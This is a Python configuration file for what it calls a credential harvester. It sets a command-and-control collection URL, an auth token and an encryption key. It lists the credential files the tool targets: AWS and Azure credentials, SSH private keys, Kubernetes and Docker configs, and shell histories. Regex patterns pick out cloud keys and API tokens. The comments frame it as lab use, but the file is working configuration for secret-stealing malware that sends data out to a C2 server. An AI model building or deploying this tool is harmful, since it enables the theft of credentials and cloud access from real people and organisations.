# config.py - Configuration for the credential harvester
import platform

# -------------------- C2 Server Settings --------------------
C2_URL = "http://192.168.252.22:5000/api/collect"   # <-- CHANGE THIS
AUTH_TOKEN = "MySuperSecretLabToken2025!"              # <-- CHANGE THIS (use a random string)

# -------------------- Encryption --------------------
# Hardcoded AES key (32 bytes for AES-256). In a real scenario you'd derive or use hybrid.
# For lab, keep this same on harvester and receiver.
AES_KEY = b"01234567890123456789012345678901"  # 32 bytes exactly

# -------------------- OS Detection --------------------
OS_TYPE = platform.system()   # 'Windows', 'Linux', 'Darwin'

# -------------------- Target Identification --------------------
# These will be filled at runtime by harvester.py

# -------------------- Scan Paths (Known high-value locations) --------------------
KNOWN_PATHS = {
    "Windows": [
        "%USERPROFILE%\\.aws\\credentials",
        "%USERPROFILE%\\.aws\\config",
        "%USERPROFILE%\\.azure\\*.json",
        "%USERPROFILE%\\.ssh\\id_*",
        "%USERPROFILE%\\.kube\\config",
        "%USERPROFILE%\\.docker\\config.json",
        "%USERPROFILE%\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt"
    ],
    "Linux": [
        "~/.aws/credentials",
        "~/.aws/config",
        "~/.azure/*.json",
        "~/.ssh/id_*",
        "~/.kube/config",
        "~/.docker/config.json",
        "~/.bash_history"
    ]
}

# -------------------- Recursive Scan Settings --------------------
RECURSIVE_SEARCH_PATHS = {
    "Windows": ["%USERPROFILE%"],
    "Linux": ["~"]
}
MAX_RECURSION_DEPTH = 3
MAX_FILE_SIZE_BYTES = 10 * 1024 * 1024   # 10 MB
ALLOWED_EXTENSIONS = {'.txt', '.cfg', '.conf', '.json', '.yml', '.yaml', '.ini', '.pem', '.key', '.env', '.bashrc', '.profile', '.zshrc', '.log'}

# -------------------- Regex Patterns for loose secrets --------------------
REGEX_PATTERNS = {
    "AWS_ACCESS_KEY": r"AKIA[0-9A-Z]{16}",
    "AWS_SECRET_KEY": r"(?i)aws_secret_access_key\s*=\s*([A-Za-z0-9/+=]{40})",
    "AZURE_TENANT_ID": r"[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}",
    "AZURE_CLIENT_SECRET": r"(?i)client_secret\s*=\s*([A-Za-z0-9_\.~-]{34})",
    "SSH_PRIVATE_KEY": r"-----BEGIN (?:RSA|DSA|EC|OPENSSH) PRIVATE KEY-----",
    "GENERIC_API_KEY": r"(?i)(api[_-]?key|token|secret)\s*[:=\s]+['\"]?([A-Za-z0-9+/=]{32,})['\"]?"
}